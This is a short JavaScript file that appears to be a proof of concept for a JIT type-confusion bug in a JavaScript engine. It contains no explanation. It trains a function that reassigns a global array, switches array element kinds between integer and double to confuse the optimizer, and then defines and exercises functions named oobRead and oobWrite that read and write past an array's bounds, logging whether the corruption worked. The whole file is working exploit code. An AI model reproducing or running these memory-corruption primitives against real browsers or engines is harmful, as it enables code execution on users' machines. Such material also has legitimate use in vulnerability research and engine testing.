function foo(y) { x = y; }
function oobRead() { return [x[20],x[24]]; }
function oobWrite(addr) { x[24] = addr; }
var arr0 = new Array(10); arr0.fill(1);arr0.a = 1;
var arr1 = new Array(10); arr1.fill(2);arr1.a = 1;
var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
var x = arr0;
var arr = new Array(30); arr.fill(4); arr.a = 1;
var b = new Array(1); b.fill(1);
var writeArr = [1.1];
var log = [];
for (let i = 0; i < 19321; i++) {
  if (i == 19319) arr2[0] = 1.1;
  foo(arr1);
}
log.push('afterloop x===arr1:'+(x===arr1)+' x[0]:'+x[0]);
x[0] = 1.1;
log.push('after x0=1.1 x[0]:'+x[0]);
for (let i = 0; i < 20000; i++) { oobRead(); }
log.push('after oobRead loop: '+String(oobRead()));
for (let i = 0; i < 20000; i++) oobWrite(1.1);
foo(arr);
log.push('after foo(arr) x===arr:'+(x===arr)+' oobRead:'+String(oobRead()));
JSON.stringify(log);
